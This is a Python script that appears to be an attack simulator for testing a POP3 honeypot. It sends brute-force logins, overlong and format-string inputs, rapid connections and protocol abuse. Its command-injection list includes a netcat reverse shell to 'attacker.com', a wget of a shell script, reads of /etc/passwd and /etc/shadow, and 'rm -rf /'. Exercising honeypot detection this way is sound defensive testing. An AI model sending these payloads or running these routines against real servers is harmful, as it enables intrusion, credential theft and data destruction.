#!/usr/bin/env python3
"""
POP3 Honeypot Attack Simulator
Simulates various attack types against POP3 honeypot for testing purposes.

Usage:
    python attack.py <host> <port> --attack <attack_type>
    python attack.py <host> <port> --all

Attack types:
    - normal: Normal POP3 session
    - brute_force: Brute force attack (15 login attempts)
    - command_injection: Shell command injection attempts
    - buffer_overflow: Buffer overflow (long inputs)
    - scanning: Fast port scanning
    - protocol_abuse: POP3 protocol abuse
    - mixed: Mixed attacks
    - all: All attack types
"""

import socket
import time
import sys
import argparse
from typing import Optional, List


class POP3Attacker:
    """POP3 server attack simulator"""

    def __init__(self, host: str, port: int, timeout: int = 5):
        self.host = host
        self.port = port
        self.timeout = timeout

    def connect(self) -> Optional[socket.socket]:
        """Establishes connection to POP3 server"""
        try:
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(self.timeout)
            sock.connect((self.host, self.port))
            # Receive welcome banner
            response = sock.recv(1024).decode('utf-8', errors='ignore')
            print(f"[CONNECT] {response.strip()}")
            return sock
        except Exception as e:
            print(f"[ERROR] Cannot connect: {e}")
            return None

    def send_command(self, sock: socket.socket, command: str) -> str:
        """Sends command and returns response"""
        try:
            sock.send(f"{command}\r\n".encode('utf-8'))
            response = sock.recv(4096).decode('utf-8', errors='ignore')
            print(f"  -> {command}")
            print(f"  <- {response.strip()}")
            return response
        except Exception as e:
            print(f"[ERROR] Send error: {e}")
            return ""

    def close(self, sock: socket.socket):
        """Closes connection"""
        try:
            sock.close()
        except:
            pass

    # ==================== ATTACK TYPES ====================

    def normal_session(self):
        """Simulates normal POP3 session"""
        print("\n" + "="*60)
        print("ATTACK: Normal POP3 session (benign)")
        print("="*60)

        sock = self.connect()
        if not sock:
            return

        try:
            self.send_command(sock, "USER john@example.com")
            time.sleep(0.5)
            self.send_command(sock, "PASS password123")
            time.sleep(0.5)
            self.send_command(sock, "STAT")
            time.sleep(0.5)
            self.send_command(sock, "LIST")
            time.sleep(0.5)
            self.send_command(sock, "QUIT")
        finally:
            self.close(sock)

        print(f"[DONE] Normal session completed\n")

    def brute_force_attack(self, attempts: int = 15):
        """Simulates brute force attack"""
        print("\n" + "="*60)
        print(f"ATTACK: Brute Force ({attempts} login attempts)")
        print("="*60)

        passwords = [
            "admin", "password", "123456", "root", "admin123",
            "password123", "qwerty", "letmein", "welcome", "monkey",
            "dragon", "master", "sunshine", "princess", "football"
        ]

        sock = self.connect()
        if not sock:
            return

        try:
            for i in range(attempts):
                username = f"admin{i % 5}"
                password = passwords[i % len(passwords)]

                self.send_command(sock, f"USER {username}")
                time.sleep(0.1)  # Fast attempts
                self.send_command(sock, f"PASS {password}")
                time.sleep(0.1)

                if (i + 1) % 5 == 0:
                    print(f"[PROGRESS] {i + 1}/{attempts} attempts...")

            self.send_command(sock, "QUIT")
        finally:
            self.close(sock)

        print(f"[DONE] Brute force completed\n")

    def command_injection_attack(self):
        """Simulates shell command injection attempts"""
        print("\n" + "="*60)
        print("ATTACK: Command Injection")
        print("="*60)

        payloads = [
            "admin; ls -la",
            "user && cat /etc/passwd",
            "root | whoami",
            "test`id`",
            "admin$(whoami)",
            "user; nc -e /bin/sh attacker.com 4444",
            "root && wget http://malicious.com/shell.sh",
            "admin' OR '1'='1",
            "user\ncat /etc/shadow",
            "test; rm -rf /"
        ]

        sock = self.connect()
        if not sock:
            return

        try:
            for i, payload in enumerate(payloads):
                print(f"\n[PAYLOAD {i+1}/{len(payloads)}]")
                self.send_command(sock, f"USER {payload}")
                time.sleep(0.3)
                self.send_command(sock, f"PASS {payload}")
                time.sleep(0.3)

            self.send_command(sock, "QUIT")
        finally:
            self.close(sock)

        print(f"[DONE] Command injection completed\n")

    def buffer_overflow_attack(self):
        """Simulates buffer overflow attack"""
        print("\n" + "="*60)
        print("ATTACK: Buffer Overflow")
        print("="*60)

        sock = self.connect()
        if not sock:
            return

        try:
            # Very long input
            print("\n[PAYLOAD 1] Long USER (2000 chars)")
            long_user = "A" * 2000
            self.send_command(sock, f"USER {long_user}")
            time.sleep(0.5)

            print("\n[PAYLOAD 2] Long PASS (3000 chars)")
            long_pass = "B" * 3000
            self.send_command(sock, f"PASS {long_pass}")
            time.sleep(0.5)

            # Format string attack
            print("\n[PAYLOAD 3] Format string")
            self.send_command(sock, "USER %s%s%s%s%s%s%s%s")
            time.sleep(0.5)
            self.send_command(sock, "PASS %x%x%x%x%x%x%x%x")
            time.sleep(0.5)

            # Combination
            print("\n[PAYLOAD 4] Combination long + format string")
            combined = "A" * 1500 + "%s%s%s%s"
            self.send_command(sock, f"USER {combined}")
            time.sleep(0.5)

            self.send_command(sock, "QUIT")
        finally:
            self.close(sock)

        print(f"[DONE] Buffer overflow completed\n")

    def scanning_attack(self, connections: int = 25):
        """Simulates fast scanning"""
        print("\n" + "="*60)
        print(f"ATTACK: Scanning ({connections} fast connections)")
        print("="*60)

        for i in range(connections):
            sock = self.connect()
            if sock:
                try:
                    self.send_command(sock, "USER scanner")
                    self.send_command(sock, "QUIT")
                except:
                    pass
                finally:
                    self.close(sock)

            time.sleep(0.05)  # Very fast connections

            if (i + 1) % 5 == 0:
                print(f"[PROGRESS] {i + 1}/{connections} connections...")

        print(f"[DONE] Scanning completed\n")

    def protocol_abuse_attack(self):
        """Simulates POP3 protocol abuse"""
        print("\n" + "="*60)
        print("ATTACK: Protocol Abuse")
        print("="*60)

        sock = self.connect()
        if not sock:
            return

        try:
            # Wrong command order
            print("\n[TEST 1] Out-of-order commands")
            self.send_command(sock, "STAT")  # Before authentication
            self.send_command(sock, "LIST")
            self.send_command(sock, "RETR 1")
            time.sleep(0.5)

            # Non-existent commands
            print("\n[TEST 2] Non-existent commands")
            self.send_command(sock, "HACK")
            self.send_command(sock, "EXPLOIT")
            self.send_command(sock, "ADMIN")
            time.sleep(0.5)

            # Empty/invalid arguments
            print("\n[TEST 3] Invalid arguments")
            self.send_command(sock, "USER")
            self.send_command(sock, "PASS")
            self.send_command(sock, "RETR")
            time.sleep(0.5)

            # Non-ASCII characters
            print("\n[TEST 4] Non-ASCII characters")
            self.send_command(sock, "USER \x00\x01\x02\x03")
            self.send_command(sock, "PASS \xff\xfe\xfd")
            time.sleep(0.5)

            # Multiple USER without PASS
            print("\n[TEST 5] Multiple USER")
            self.send_command(sock, "USER test1")
            self.send_command(sock, "USER test2")
            self.send_command(sock, "USER test3")
            time.sleep(0.5)

            self.send_command(sock, "QUIT")
        finally:
            self.close(sock)

        print(f"[DONE] Protocol abuse completed\n")

    def mixed_attack(self):
        """Simulates mixed attack types"""
        print("\n" + "="*60)
        print("ATTACK: Mixed (combination of different techniques)")
        print("="*60)

        sock = self.connect()
        if not sock:
            return

        try:
            # Combination command injection + long input
            print("\n[MIX 1] Command injection + long input")
            payload = "admin; ls -la" + "A" * 500
            self.send_command(sock, f"USER {payload}")
            time.sleep(0.3)

            # Brute force with injection
            print("\n[MIX 2] Brute force with injection")
            for i in range(5):
                self.send_command(sock, f"USER admin{i}; whoami")
                self.send_command(sock, f"PASS password' OR '1'='1")
                time.sleep(0.1)

            # Protocol abuse + buffer overflow
            print("\n[MIX 3] Protocol abuse + buffer overflow")
            self.send_command(sock, "STAT " + "X" * 1000)
            self.send_command(sock, "INVALID_CMD " + "%s%s%s%s")
            time.sleep(0.3)

            self.send_command(sock, "QUIT")
        finally:
            self.close(sock)

        print(f"[DONE] Mixed attack completed\n")

    def run_all_attacks(self):
        """Runs all attack types"""
        print("\n" + "="*60)
        print("RUNNING ALL ATTACKS")
        print("="*60)

        attacks = [
            ("Normal Session", self.normal_session),
            ("Brute Force", self.brute_force_attack),
            ("Command Injection", self.command_injection_attack),
            ("Buffer Overflow", self.buffer_overflow_attack),
            ("Scanning", self.scanning_attack),
            ("Protocol Abuse", self.protocol_abuse_attack),
            ("Mixed Attack", self.mixed_attack),
        ]

        for name, attack_func in attacks:
            print(f"\n\n>>> Starting: {name}")
            time.sleep(1)
            try:
                attack_func()
            except Exception as e:
                print(f"[ERROR] {name} failed: {e}")
            time.sleep(2)  # Pause between attacks

        print("\n" + "="*60)
        print("ALL ATTACKS COMPLETED")
        print("="*60)


def main():
    parser = argparse.ArgumentParser(
        description="POP3 Honeypot Attack Simulator",
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Usage examples:
  python attack.py localhost 110 --attack brute_force
  python attack.py 192.168.1.100 110 --attack command_injection
  python attack.py honeypot.example.com 110 --all
  python attack.py localhost 110 --attack scanning --count 50
        """
    )

    parser.add_argument("host", help="IP address or hostname of honeypot")
    parser.add_argument("port", type=int, help="POP3 port (default 110)")
    parser.add_argument(
        "--attack",
        choices=[
            "normal", "brute_force", "command_injection",
            "buffer_overflow", "scanning", "protocol_abuse", "mixed"
        ],
        help="Attack type to execute"
    )
    parser.add_argument(
        "--all",
        action="store_true",
        help="Run all attack types"
    )
    parser.add_argument(
        "--count",
        type=int,
        default=15,
        help="Number of attempts for brute_force or scanning (default 15)"
    )
    parser.add_argument(
        "--timeout",
        type=int,
        default=5,
        help="Connection timeout in seconds (default 5)"
    )

    args = parser.parse_args()

    if not args.attack and not args.all:
        parser.error("You must specify --attack or --all")

    attacker = POP3Attacker(args.host, args.port, args.timeout)

    print(f"\n{'='*60}")
    print(f"POP3 Attack Simulator")
    print(f"Target: {args.host}:{args.port}")
    print(f"{'='*60}\n")

    try:
        if args.all:
            attacker.run_all_attacks()
        elif args.attack == "normal":
            attacker.normal_session()
        elif args.attack == "brute_force":
            attacker.brute_force_attack(args.count)
        elif args.attack == "command_injection":
            attacker.command_injection_attack()
        elif args.attack == "buffer_overflow":
            attacker.buffer_overflow_attack()
        elif args.attack == "scanning":
            attacker.scanning_attack(args.count)
        elif args.attack == "protocol_abuse":
            attacker.protocol_abuse_attack()
        elif args.attack == "mixed":
            attacker.mixed_attack()
    except KeyboardInterrupt:
        print("\n\n[INTERRUPTED] Attack interrupted by user")
        sys.exit(1)
    except Exception as e:
        print(f"\n[FATAL ERROR] {e}")
        sys.exit(1)

    print(f"\n{'='*60}")
    print("Check honeypot logs:")
    print("  docker-compose logs -f honeypot")
    print("  docker exec -it pop3_honeypot sqlite3 /app/data/honeypot.db")
    print(f"{'='*60}\n")


if __name__ == "__main__":
    main()
